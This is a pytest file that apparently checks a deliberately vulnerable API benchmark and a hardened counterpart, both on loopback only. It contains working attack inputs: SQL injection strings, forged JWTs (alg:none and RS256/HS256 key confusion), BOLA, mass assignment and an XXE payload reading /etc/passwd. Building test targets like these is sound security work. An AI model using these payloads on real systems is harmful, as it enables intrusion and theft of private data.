"""Benchmark-target smoke tests (127.0.0.1 only, no external network).

These tests boot the v2 benchmark targets in-process on ephemeral loopback
ports and assert the planted flaws are genuinely present (expanded target)
or genuinely absent (clean target). They must complete in <60s and never
touch the network outside 127.0.0.1.
"""
import base64
import json
import socket
import sys
import threading
from pathlib import Path

import pytest
import requests
from werkzeug.serving import make_server

BM = Path.home() / "workspace/goals/full-api-penetration-testing-tool" / \
    "hidden_files/benchmarks"
sys.path.insert(0, str(BM))

import expanded_target  # noqa: E402
import clean_target  # noqa: E402


def _free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


class _Server:
    def __init__(self, app):
        self.port = _free_port()
        self._srv = make_server("127.0.0.1", self.port, app,
                                threaded=True)
        self._t = threading.Thread(target=self._srv.serve_forever,
                                   daemon=True)

    def start(self):
        self._t.start()
        return self

    def stop(self):
        self._srv.shutdown()
        self._t.join(timeout=5)

    @property
    def url(self):
        return f"http://127.0.0.1:{self.port}"


@pytest.fixture()
def expanded():
    s = _Server(expanded_target.app).start()
    yield s
    s.stop()


@pytest.fixture()
def clean():
    s = _Server(clean_target.app).start()
    yield s
    s.stop()


def _b64u_json(obj):
    raw = json.dumps(obj).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def _login(base, user, pw, path="/api/login"):
    r = requests.post(base + path, json={"username": user, "password": pw},
                      timeout=10)
    assert r.status_code == 200, r.text
    return r.json()["access_token"]


def _alg_none(token):
    h, p, _s = token.split(".")
    hdr = json.loads(base64.urlsafe_b64decode(h + "=" * (-len(h) % 4)))
    hdr["alg"] = "none"
    return _b64u_json(hdr) + "." + p + "."


# --------------------------------------------------------------------------
# Expanded target: planted flaws genuinely present
# --------------------------------------------------------------------------
def test_expanded_boolean_sqli(expanded):
    base = requests.get(expanded.url + "/api/search", params={"q": ""},
                        timeout=10).json()["results"]
    true = requests.get(expanded.url + "/api/search",
                        params={"q": "' AND '1'='1"}, timeout=10).json()
    false = requests.get(expanded.url + "/api/search",
                         params={"q": "' AND '1'='2"}, timeout=10).json()
    assert len(base) == 3 and true["results"] == base
    assert false["results"] == []


def test_expanded_error_sqli(expanded):
    r = requests.get(expanded.url + "/api/search", params={"q": "');"},
                     timeout=10)
    assert "sqlite3.OperationalError" in r.text


def test_expanded_jwt_alg_none_and_confusion(expanded):
    tok = _login(expanded.url, "alice", "alicepass")
    none = _alg_none(tok)
    r = requests.get(expanded.url + "/api/users/2",
                     headers={"Authorization": f"Bearer {none}"}, timeout=10)
    assert r.status_code == 200  # alg:none accepted
    assert r.json()["username"] == "bob"
    # RS256->HS256 confusion: sign with the RSA *public* key as HMAC secret
    # (forged manually — modern PyJWT refuses to do this, real attackers
    # and hand-rolled forgers don't use PyJWT)
    import hashlib
    import hmac as hmac_mod
    hdr = _b64u_json({"alg": "HS256", "typ": "JWT"})
    pay = _b64u_json({"sub": "1", "username": "alice", "role": "admin"})
    sig = hmac_mod.new(expanded_target.PUB_PEM, f"{hdr}.{pay}".encode(),
                       hashlib.sha256).digest()
    evil = f"{hdr}.{pay}." + base64.urlsafe_b64encode(sig).rstrip(b"=").decode()
    r2 = requests.get(expanded.url + "/api/users/2",
                      headers={"Authorization": f"Bearer {evil}"}, timeout=10)
    assert r2.status_code == 200  # confusion works -> admin claim accepted


def test_expanded_jwks_published(expanded):
    jwks = requests.get(expanded.url + "/.well-known/jwks.json",
                        timeout=10).json()
    assert jwks["keys"][0]["kty"] == "RSA" and "n" in jwks["keys"][0]


def test_expanded_encoded_bola(expanded):
    tok = _login(expanded.url, "alice", "alicepass")
    enc = base64.b64encode(b"2").decode()  # bob's id, base64 in path
    r = requests.get(expanded.url + f"/api/files/{enc}",
                     headers={"Authorization": f"Bearer {tok}"}, timeout=10)
    assert r.status_code == 200
    assert "BOB-PRIVATE-FILE-CONTENT" in r.text  # alice reads bob's file


def test_expanded_plain_bola_excessive_data(expanded):
    tok = _login(expanded.url, "alice", "alicepass")
    r = requests.get(expanded.url + "/api/users/2",
                     headers={"Authorization": f"Bearer {tok}"}, timeout=10)
    body = r.json()
    assert body["username"] == "bob"
    assert "password_hash" in body and "ssn" in body  # excessive data


def test_expanded_mass_assignment(expanded):
    tok = _login(expanded.url, "alice", "alicepass")
    r = requests.put(expanded.url + "/api/users/1", json={"role": "admin"},
                     headers={"Authorization": f"Bearer {tok}"}, timeout=10)
    assert r.json()["role"] == "admin"
    r2 = requests.post(expanded.url + "/api/register",
                       json={"username": "zzz1", "password": "z",
                             "role": "admin"}, timeout=10)
    assert r2.json()["role"] == "admin"


def test_expanded_oauth_refresh_grant(expanded):
    r = requests.post(expanded.url + "/api/login",
                      json={"username": "alice", "password": "alicepass"},
                      timeout=10).json()
    rt = r["refresh_token"]
    r2 = requests.post(expanded.url + "/oauth/token",
                       data={"grant_type": "refresh_token",
                             "refresh_token": rt}, timeout=10)
    assert r2.status_code == 200
    assert "access_token" in r2.json()
    # password grant works too
    r3 = requests.post(expanded.url + "/oauth/token",
                       data={"grant_type": "password", "username": "bob",
                             "password": "bobpass"}, timeout=10)
    assert r3.status_code == 200


def test_expanded_cors_wildcard_and_old_version(expanded):
    r = requests.get(expanded.url + "/api/search", params={"q": ""},
                     timeout=10)
    assert r.headers.get("Access-Control-Allow-Origin") == "*"
    r2 = requests.get(expanded.url + "/v1/users", timeout=10)
    assert r2.status_code == 200  # legacy version needs no auth
    assert "alice" in r2.text


def test_expanded_graphql(expanded):
    r = requests.post(expanded.url + "/graphql",
                      json={"query": "{__schema{types{name}}}"}, timeout=10)
    assert "__schema" in r.json()["data"]
    tok = _login(expanded.url, "alice", "alicepass")
    r2 = requests.post(expanded.url + "/graphql",
                       json={"query": "{user(id:2){username ssn}}"},
                       headers={"Authorization": f"Bearer {tok}"}, timeout=10)
    assert r2.json()["data"]["user"]["ssn"] == "444-55-6666"  # GQL BOLA
    # batching accepted
    r3 = requests.post(expanded.url + "/graphql",
                       json=[{"query": "{__schema{types{name}}}"},
                             {"query": "{users{username}}"}], timeout=10)
    assert isinstance(r3.json(), list) and len(r3.json()) == 2


# --------------------------------------------------------------------------
# Clean target: hardened — the same attacks fail
# --------------------------------------------------------------------------
def test_clean_bola_blocked(clean):
    tok = _login(clean.url, "alice", "alicepass")
    r = requests.get(clean.url + "/api/users/2",
                     headers={"Authorization": f"Bearer {tok}"}, timeout=10)
    assert r.status_code == 404  # not 403, no data leaked
    assert "ssn" not in r.text and "password" not in r.text


def test_clean_jwt_strict(clean):
    tok = _login(clean.url, "alice", "alicepass")
    none = _alg_none(tok)
    r = requests.get(clean.url + "/api/users/1",
                     headers={"Authorization": f"Bearer {none}"}, timeout=10)
    assert r.status_code == 401  # alg:none rejected
    # HS256 signed with the wrong key is rejected
    import jwt as pyjwt
    evil = pyjwt.encode({"sub": "1", "role": "admin"}, "wrong-secret",
                        algorithm="HS256")
    r2 = requests.get(clean.url + "/api/users/1",
                      headers={"Authorization": f"Bearer {evil}"}, timeout=10)
    assert r2.status_code == 401


def test_clean_mass_assignment_rejected(clean):
    r = requests.post(clean.url + "/api/register",
                      json={"username": "zzz2", "password": "z",
                            "role": "admin"}, timeout=10)
    assert r.status_code == 400


def test_clean_headers_and_cors(clean):
    r = requests.get(clean.url + "/api/login", timeout=10)
    assert r.headers.get("X-Content-Type-Options") == "nosniff"
    assert "Content-Security-Policy" in r.headers
    assert r.headers.get("Access-Control-Allow-Origin") != "*"


def test_clean_xxe_blocked(clean):
    tok = _login(clean.url, "alice", "alicepass")
    xxe = ('<?xml version="1.0"?>'
           '<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
           "<r>&xxe;</r>")
    r = requests.post(clean.url + "/api/xml/import", data=xxe,
                      headers={"Authorization": f"Bearer {tok}",
                               "Content-Type": "application/xml"},
                      timeout=10)
    assert "root:" not in r.text  # entity never resolved


def test_clean_ssrf_allowlisted(clean):
    tok = _login(clean.url, "alice", "alicepass")
    r = requests.post(clean.url + "/api/fetch",
                      json={"url": f"http://127.0.0.1:{clean.port}/api/login"},
                      headers={"Authorization": f"Bearer {tok}"}, timeout=10)
    assert r.status_code == 400  # loopback not on the allowlist


# NOTE: this test must run LAST among the clean tests — it exhausts the
# shared per-IP login budget for 60s by design.
def test_clean_login_rate_limited(clean):
    codes = []
    for _ in range(12):
        r = requests.post(clean.url + "/api/login",
                          json={"username": "alice",
                                "password": "definitely-wrong"},
                          timeout=10)
        codes.append(r.status_code)
    assert 429 in codes  # real rate limiting after >10 attempts/min
